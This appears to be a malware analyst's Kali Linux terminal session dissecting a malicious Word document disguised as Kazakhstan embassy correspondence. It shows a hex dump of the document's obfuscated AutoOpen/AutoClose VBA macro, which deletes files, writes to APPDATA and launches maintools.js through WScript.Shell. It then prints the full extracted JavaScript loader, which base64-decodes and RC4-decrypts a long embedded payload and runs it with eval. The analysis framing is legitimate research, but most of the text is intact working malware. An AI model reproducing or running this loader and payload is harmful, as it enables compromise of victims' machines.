00001680: 46 75 6E 00 63 74 69 6F  6E 20 51 37 00 4A 4F 68  Fun.ction Q7.JOh
00001690: 6E 35 70 49 6C 00 36 34  38 4C 36 56 34 33 00 56  n5pIl.648L6V43.V
000016A0: 28 45 6A 71 74 4E 52 00  4B 4D 52 69 56 74 69 51  (EjqtNR.KMRiVtiQ
000016B0: 00 62 53 62 6C 71 36 37  28 02 29 01 3F 42 79 74  .bSblq67(.).?Byt
000016C0: 65 2C 20 00 4D 35 77 49  33 32 52 33 00 56 46 32  e, .M5wI32R3.VF2
000016D0: 67 35 42 32 31 10 45 4B  34 64 01 1D 4C 6F 6E 02  g5B21.EK4d..Lon.
000016E0: 67 03 26 6F 6F 6C 65 61  6E 00 0D 0A 44 69 6D 20  g.&oolean...Dim 
000016F0: 54 48 00 51 4E 66 55 37  36 6E 6C 00 53 62 74 4A  TH.QNfU76nl.SbtJ
00001700: 35 6E 58 38 48 4C 59 36  05 4C 0D 0A 13 1E 3D 00  5nX8HLY6.L....=.
00001710: 20 34 35 0D 0A 46 6F 72  84 20 69 00 7E 30 20 54   45..For. i.~0 T
00001720: 6F 93 3A 20 2D 20 31 0D  0A 13 58 69 29 3B 80 1C  o.: - 1...Xi);..
00001730: 16 0D 58 00 2D 12 3D 97  48 28 28 43 93 55 01 25  ..X.-.=.H((C.U.%
00001740: 39 39 29 20 81 03 28 04  69 20 00 D4 20 32 35 34  99) ..(.i .. 254
00001750: 29 00 29 0D 0A 4E 65 78  74 20 18 69 0D 0A 90 B2  ).)..Next .i....
00001760: 80 4D 54 72 75 22 65 00  5E 6E 64 20 05 C7 0D 0A  .MTru"e.^nd ....
00001770: 00 53 75 62 20 41 75 74  6F 40 43 6C 6F 73 65 28  .Sub Auto@Close(
00001780: 80 10 4F 20 6E 20 45 72  72 00 2B 52 65 0C 73 75  ..O n Err.+Re.su
00001790: 40 82 81 14 0D 0A 4B 69  48 6C 6C 20 0B 80 0D 0A  @.....KiHll ....
000017A0: 93 0A 53 00 65 74 20 52  37 4B 73 37 00 75 67 34  ..S.et R7Ks7.ug4
000017B0: 68 52 52 32 77 10 65 4F  79 37 40 1F 43 72 65 00  hRR2w.eOy7@.Cre.
000017C0: 61 74 65 4F 62 6A 65 63  00 74 28 22 53 63 72 69  ateObjec.t("Scri
000017D0: 70 00 74 69 6E 67 2E 46  69 6C 80 65 53 79 73 74  p.ting.Fil.eSyst
000017E0: 65 6D C3 06 06 22 00 21  CE 0F 2E 44 65 6C 65 14  em...".!...Dele.
000017F0: 74 65 C1 0A 20 8D 99 26  20 22 80 5C 2A 2E 2A 22  te.. ..& ".\*.*"
00001800: 2C 20 03 38 E1 15 20 4E  6F 74 68 00 1C 43 40 C0  , .8.. Noth..C@.
00001810: 3D 21 07 3F 4F 70 65 6E  CA 3E 47 6F 01 C1 7F 6E  =!.?Open.>Go...n
00001820: 4F 57 71 6E 6E 70 20 4B  58 66 52 4F 83 96 4E 45  OWqnnp KXfRO..NE
00001830: 00 6E 72 4B 78 66 38 6C  35 06 31 80 81 01 9B 4E  .nrKxf8l5.1....N
00001840: 31 38 45 6F 00 69 36 4F  47 36 54 32 72 C0 4E 6F  18Eo.i6OG6T2r.No
00001850: 56 6C 34 31 02 BE 81 A6  4F C3 0C 19 AF 40 6C D1  Vl41....O....@l.
00001860: 0F 3D 20 01 3A 4C 05 00  25 41 40 CD 76 65 44 6F  .= .:L..%A@.veDo
00001870: 63 01 80 62 6E 74 2E 46  75 6C 6C 8F C1 E7 80 48  c..bnt.Full....H
00001880: 89 22 40 57 46 72 65 42  47 53 40 65 00 33 20 28  ."@WFreBGS@e.3 (
00001890: 15 0E 20 81 B8 42 A0 69  6E 61 72 79 81 C4 23 89  .. ..B.inary..#.
000018A0: 11 01 E3 15 45 32 6B 76  70 6D 52 10 31 37 53 49  ....E2kvpmR.17SI
000018B0: 67 70 0D 0A 52 DE 65 C1  1D 89 03 51 1F 00 13 47  gp..R.e....Q...G
000018C0: E0 3F CA 0A 60 2C 20 31  2C 20 08 07 C3 0C 4B 00  .?..`, 1, ....K.
000018D0: 71 47 33 31 50 63 67 77  00 54 63 32 6F 4C 34 37  qG31Pcgw.Tc2oL47
000018E0: 68 A0 6A 64 37 4F 69 61  12 53 A4 8A 05 34 04 3D  h.jd7Oia.S...4.=
000018F0: C1 8E 43 6F 6E 76 28 01  68 0A 2C 20 76 62 55 6E  ..Conv(.h., vbUn
00001900: 69 30 63 6F 64 65 40 10  02 33 33 34 00 72 74 52  i0code@..334.rtR
00001910: 42 49 55 33 79 00 4A 4F  32 63 6D 4D 56 75 40 2C  BIU3y.JO2cmMVu@,
00001920: 20 49 34 6A 38 A0 93 53  00 35 53 46 64 33 34 4C   I4j8..S.5SFd34L
00001930: 33 20 67 77 59 51 44 E3  11 56 55 00 79 35 6F 6A  3 gwYQD..VU.y5oj
00001940: 31 31 32 66 80 4C 77 35  31 68 36 53 C0 43 47 20  112f.Lw51h6S.CG 
00001950: 19 CE 02 2E 59 76 62 73  62 59 2E C0 72 65 67 65  ....YvbsbY..rege
00001960: 78 70 C1 57 8E 06 00 2E  50 61 74 74 65 72 6E 01  xp.W....Pattern.
00001970: 80 07 22 4D 78 4F 48 38  70 00 63 72 6C 65 70 44  .."MxOH8p.crlepD
00001980: 33 53 00 52 66 46 35 66  66 56 54 00 79 38 36 58  3S.RfF5ffVT.y86X
00001990: 65 34 31 4C 00 32 71 4C  6E 71 54 64 35 00 64 35  e41L.2qLnqTd5.d5
000019A0: 52 37 49 71 38 37 00 6D  57 47 45 53 35 35 66 00  R7Iq87.mWGES55f.
000019B0: 73 77 67 47 38 34 68 49  00 52 64 58 37 34 64 6C  swgG84hI.RdX74dl
000019C0: 62 00 31 53 69 46 4F 6B  52 31 7C 48 68 00 B4 21  b.1SiFOkR1|Hh..!
000019D0: 5E 52 1B E0 0D 6F 11 45  68 78 65 63 60 BD 28 F3  ^R...o.Ehxec`.(.
000019E0: 2B C4 27 59 00 35 74 34  55 6C 37 6F 33 00 38 35  +.'Y.5t4Ul7o3.85
000019F0: 71 4B 34 59 44 68 20 72  0D 0A 49 66 13 28 2E 43  qK4YDh r..If.(.C
00001A00: 30 6F 75 6E 74 60 0D C0  A6 68 65 4B A0 B0 D1 67  0ount`...heK...g
00001A10: 45 C0 8E 49 66 43 AC 45  20 61 63 68 20 4E 0F 34  E..IfC.E ach N.4
00001A20: 20 49 3E 6E 55 34 EF 11  E0 0D 50 08 C0 89 72 73   I>nU4....P...rs
00001A30: 40 74 49 6E 64 65 78 00  7D 78 1C 69 74 01 5E 03  @tIndex.}x.it.^.
00001A40: A3 E3 3C 57 6B 34 00 6F  33 58 37 78 31 31 33 0C  ..<Wk4.o3X7x113.
00001A50: 34 6A 09 5C 81 46 4B 44  58 6C 00 31 38 71 59 34  4j.\.FKDXl.18qY4
00001A60: 72 63 54 07 41 51 A3 78  AA 02 3D 20 31 36 38 FC  rcT.AQ.x..= 168.
00001A70: 32 37 05 62 CB 09 29 05  00 29 50 61 F0 18 F8 2B  27.b..)..)Pa...+
00001A80: 20 38 00 64 0A 09 62 2D  E0 95 D2 E5 11 4B 0E 29   8.d..b-.....K.)
00001A90: 2C 20 EA 13 2B 20 31 18  29 20 54 DE 30 8D A8 3D  , ..+ 1.) T.0..=
00001AA0: 20 45 00 6E 76 69 72 6F  6E 28 22 00 61 70 70 64   E.nviron(".appd
00001AB0: 61 74 61 22 04 29 20 91  55 4D 69 63 72 6F 00 73  ata".) .UMicro.s
00001AC0: 6F 66 74 5C 57 69 6E 30  64 6F 77 73 F4 26 2F 5E  oft\Win0dows.&/^
00001AD0: 3D 20 7F 2F 5E 2F 5E E1  5F 31 32 C0 24 01 0E 9F  = ./^/^._12.$...
00001AE0: 5E 46 00 6F 6C 64 65 72  45 78 69 F0 73 74 73 28  ^F.olderExi.sts(
00001AF0: 6C 0A 95 0D DF 0B DF 0B  7F 73 5E 21 27 0F 61 13  l........s^!'.a.
00001B00: 69 F0 07 03 61 A2 1F 37  00 36 34 42 35 50 68 34  i...a..7.64B5Ph4
00001B10: 36 7C 56 68 F0 6E D8 00  80 26 D8 55 4B 90 3D 0B  6|Vh.n...&.UK.=.
00001B20: DF 68 D0 68 22 91 13 6D  61 69 6E 62 74 70 89 73  .h.h"..mainbtp.s
00001B30: 2E 6A 31 13 31 66 20 2A  28 2B 74 29 DD 58 4B 4A  .j1.1f *(+t).XKJ
00001B40: 08 50 75 F8 74 20 23 29  01 92 54 8C 22 82 7B 6B  .Pu.t #)..T.".{k
00001B50: 02 C1 90 0F 72 61 73 65  20 9C 02 62 10 00 36 36  ....rase ..b..66
00001B60: 42 70 4A 4D 67 78 60 58  42 6F 32 68 90 0D 2B 1B  BpJMgx`XBo2h..+.
00001B70: 57 81 63 79 2E 53 68 65  6C 6C 51 1A 02 52 FA 02  W.cy.ShellQ..R..
00001B80: 2E 52 75 6E 20 22 39 00  00 20 2B CC 80 00 01 74  .Run "9.. +....t
00001B90: 01 22 20 00 45 7A 5A 45  54 63 53 58 00 79 4B 41  ." .EzZETcSX.yKA
00001BA0: 64 46 5F 65 35 18 49 32  69 51 A4 1C 69 53 61 76  dF_e5.I2iQ..iSav
00001BB0: 17 C1 88 11 3A B2 78 4D  D9 76 3A 0D 0A 9F 7F 0D  ....:.xM.v:.....
00001BC0: 60 19 3F 04 04 8D 22 04  0D 0A 1B 00 00           `.?..."......
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ strings -eb -9 ./49b367ac261a722a7c2bbbc328c32545                          
                                                                             
          
                                                                                                                         
, 24 (5-H
: (+358)9 4247 2040
 (+358)9 4247 2039 
 kgt@kazembassy.fi
Unioninkatu, 24 (5th floor)
00130 Helsinki, Finland
Phone: (+358)9 4247 2040
Fax: (+358)9 4247 2039
E-mail: kgt@kazembassy.f
Root Entry
WordDocument
ObjectPool
_1541577328
C:\Program Files\Microsoft Office\Office
picture.jpg
Ole10Native
SummaryInformation
DocumentSummaryInformation
C:\Users\John\AppData\Local\Temp\picture.jpg
picture.jpg"
C:\Users\John\Pictures\picture.jpg
*\Rffff*035a02f261
*\R1*#17b
vbscript.regexp
MxOH8pcrlepD3SRfF5ffVTy86Xe41L2qLnqTd5d5R7Iq87mWGES55fswgG84hIRdX74dlb1SiFOkR1Hh
FirstIndex
\Microsoft\Windows
Scripting.FileSystemObject
FolderExists
maintools.js
WScript.Shell
 EzZETcSXyKAdF_e5I2i1*
hisDocument
_VBA_PROJECT
PROJECTwm
(1Normal.ThisDocument
*\G{000204EF-0000-0000-C000-000000000046}#4.1#9#C:\PROGRA~1\COMMON~1\MICROS~1\VBA\VBA7\VBE7.DLL#Visual Basic For Applications
\G{00020905-0000-0000-C000-000000000046}#8.5#0#C:\Program Files\Microsoft Office\Office14\MSWORD.OLB#Microsoft Word 14.0 Object Library
*\G{00020430-0000-0000-C000-000000000046}#2.0#0#C:\Windows\system32\stdole2.tlb#OLE Automation
*\CNormal
*\CNormalg
\G{2DF8D04C-5BFA-101B-BDE5-00AA0044DE52}#2.5#0#C:\Program Files\Common Files\Microsoft Shared\OFFICE14\MSO.DLL#Microsoft Office 14.0 Object Library
ThisDocument
0;5a02e6e6
ThisDocument
035a02f261
ThisDocument
Default Paragraph Font
Table Normal
Project.Module1.AutoClose
Project.Module1.AutoOpen
PROJECT.MODULE1.AUTOOPEN
PROJECT.MODULE1.AUTOCLOSE
Times New Roman
Cambria Math
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ nano get_payload.py
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ python get_payload.py
                                                                                                                                                                                                                                            
┌──(kali㉿kali)-[~/Downloads]
└─$ cat payload.js     
try{var wvy1 = WScript.Arguments;var ssWZ = wvy1(0);var ES3c = y3zb();ES3c = LXv5(ES3c);ES3c = CpPT(ssWZ,ES3c);eval(ES3c);  
}catch (e)
{WScript.Quit();}function MTvK(CgqD){var XwH7 = CgqD.charCodeAt(0);if (XwH7 === 0x2B || XwH7 === 0x2D) return 62
if (XwH7 === 0x2F || XwH7 === 0x5F) return 63
if (XwH7 < 0x30) return -1
if (XwH7 < 0x30 + 10) return XwH7 - 0x30 + 26 + 26
if (XwH7 < 0x41 + 26) return XwH7 - 0x41
if (XwH7 < 0x61 + 26) return XwH7 - 0x61 + 26
}function LXv5(d27x){var LUK7 = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";var i;var j;var n6T8;if (d27x.length % 4 > 0)
return;var CHlB = d27x.length;var V8eR = d27x.charAt(CHlB - 2) === '=' ? 2 : d27x.charAt(CHlB - 1) === '=' ? 1 : 0
var mjqo = new Array(d27x.length * 3 / 4 - V8eR);var z8Ht = V8eR > 0 ? d27x.length - 4 : d27x.length;var t2JG = 0;function XGH6 (b0tQ){mjqo[t2JG++] = b0tQ;}for (i = 0,j = 0; i < z8Ht; i += 4,j += 3){n6T8 = (MTvK(d27x.charAt(i)) << 18) | (MTvK(d27x.charAt(i + 1)) << 12) | (MTvK(d27x.charAt(i + 2)) << 6) | MTvK(d27x.charAt(i + 3));XGH6((n6T8 & 0xFF0000) >> 16)
XGH6((n6T8 & 0xFF00) >> 8)
XGH6(n6T8 & 0xFF)
}if (V8eR === 2){n6T8 = (MTvK(d27x.charAt(i)) << 2) | (MTvK(d27x.charAt(i + 1)) >> 4)
XGH6(n6T8 & 0xFF)
}else if (V8eR === 1){n6T8 = (MTvK(d27x.charAt(i)) << 10) | (MTvK(d27x.charAt(i + 1)) << 4) | (MTvK(d27x.charAt(i + 2)) >> 2)
XGH6((n6T8 >> 8) & 0xFF)
XGH6(n6T8 & 0xFF)
}return mjqo
}function CpPT(bOe3,F5vZ)
{var AWy7 = [];var V2Vl = 0;var qyCq;var mjqo = '';for (var i = 0; i < 256; i++)
{AWy7[i] = i;}for (var i = 0; i < 256; i++)
{V2Vl = (V2Vl + AWy7[i] + bOe3.charCodeAt(i % bOe3.length)) % 256;qyCq = AWy7[i];AWy7[i] = AWy7[V2Vl];AWy7[V2Vl] = qyCq;}var i = 0;var V2Vl = 0;for (var y = 0; y < F5vZ.length; y++)
{i = (i + 1) % 256;V2Vl = (V2Vl + AWy7[i]) % 256;qyCq = AWy7[i];AWy7[i] = AWy7[V2Vl];AWy7[V2Vl] = qyCq;mjqo += String.fromCharCode(F5vZ[y] ^ AWy7[(AWy7[i] + AWy7[V2Vl]) % 256]);}return mjqo;}function y3zb()
{var qGxZ = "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